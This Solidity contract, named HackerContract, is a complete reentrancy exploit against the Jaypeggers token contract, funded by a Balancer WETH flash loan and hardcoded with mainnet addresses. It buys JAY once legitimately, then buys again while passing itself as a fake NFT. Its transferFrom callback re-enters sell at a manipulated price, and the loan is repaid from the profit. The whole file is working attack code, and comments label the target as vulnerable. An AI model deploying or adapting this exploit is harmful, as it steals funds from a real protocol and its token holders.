// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IWETH9 {
    function deposit() external payable;         // Wrap ETH → WETH
    function withdraw(uint256 wad) external;    // Unwrap WETH → ETH
    function transfer(address to, uint256 value) external returns (bool); // ERC20 transfer
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
}

interface IFlashLoanRecipient {
   function receiveFlashLoan(
        IERC20[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory userData
    ) external;
}

interface IVault {
    function flashLoan(
        IFlashLoanRecipient recipient,
        IERC20[] memory tokens,
        uint256[] memory amounts,
        bytes memory userData
    ) external;
}


interface JaypeggersV1 {
    function buyJay(
        address[] calldata erc721TokenAddress,
        uint256[] calldata erc721Ids,
        address[] calldata erc1155TokenAddress,
        uint256[] calldata erc1155Ids,
        uint256[] calldata erc1155Amounts
    ) external payable;

    function sell(uint256 value) external;

    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
}



contract HackerContract is IFlashLoanRecipient {

    address public owner;
    address constant balancerVaultAddress = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    // Jaypeggers vulnerable contract
    address constant jaypeggersAddress = 0xf2919D1D80Aff2940274014bef534f7791906FF2;
 
    IWETH9 constant WETH = IWETH9(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);




    uint amountFlashloan;
    uint amount1;
    uint amount2;



    // 
    uint jayBought;

    modifier onlyOwner() {
        require(msg.sender == owner, "Not owner");
        _;
    }

    constructor(uint _amountFlashloan, uint _amount1, uint _amount2) payable {
        amountFlashloan = _amountFlashloan;
        amount1 = _amount1; 
        amount2 = _amount2;
        owner = msg.sender;
    }   



 function receiveFlashLoan(
        IERC20[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory userData
    ) external 
    {

        // convert WETH to ETH
        WETH.withdraw(WETH.balanceOf(address(this)));

        // 1st buy 
        JaypeggersV1 Jay = JaypeggersV1(jaypeggersAddress);


        address[] memory erc721TokenAddress; 
        uint256[] memory erc721Ids;
        address[] memory erc1155TokenAddress;
        uint256[] memory erc1155Ids;
        uint256[] memory erc1155Amounts;

        // 1st buy that is legit, get some Jay tokens
        uint JayBalance = Jay.balanceOf(address(this));
        Jay.buyJay {value: amount1}(
            erc721TokenAddress,
            erc721Ids,
            erc1155TokenAddress,
            erc1155Ids,
            erc1155Amounts
        );

        jayBought = Jay.balanceOf(address(this)) - JayBalance;

        // 2nd buy with NFT to exploit reentrancy
        erc721TokenAddress = new address[](1);
        erc721Ids = new uint256[](1);
        erc721TokenAddress[0] = address(this);
        erc721Ids[0] = 1; 

        // buyjay will call transferFrom on the NFT, which will reenter sell
        // as ETH have been sent to Jay contract, we will be able to sell at a much bigger price
        Jay.buyJay {value: amount2}(
            erc721TokenAddress,
            erc721Ids,
            erc1155TokenAddress,
            erc1155Ids,
            erc1155Amounts
        );

        // now sell that 2nd amount of jay bought which was only used to manipulate price and enter again
        Jay.approve( jaypeggersAddress, Jay.balanceOf(address(this)) );
        Jay.sell(Jay.balanceOf(address(this)));

        // pay back flashloan         
        WETH.deposit {value: amounts[0]}();
        WETH.transfer(
            balancerVaultAddress,
            amounts[0]
        );

    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        // reenter sell
        JaypeggersV1 Jay = JaypeggersV1(jaypeggersAddress);
        Jay.approve(jaypeggersAddress,jayBought);
        Jay.sell(jayBought);
        
    }

    function Hack() external onlyOwner {

      
        // flashloan        
        IVault balancerVault = IVault(balancerVaultAddress);
       
        IERC20[] memory tokens = new IERC20[](1);
        uint256[] memory amounts = new uint256[](1);

        tokens[0] = IERC20(address(WETH)); // WETH;
        amounts[0] = amountFlashloan; // borrow amountFlashloan WETH

        //uint256 start = WETH.balanceOf(address(receiver));
        balancerVault.flashLoan(IFlashLoanRecipient(address(this)), tokens, amounts, "");

    }

    // Accept ETH sent to this contract
    receive() external payable {}

    // Optional fallback for non-empty calldata
    fallback() external payable {}

}
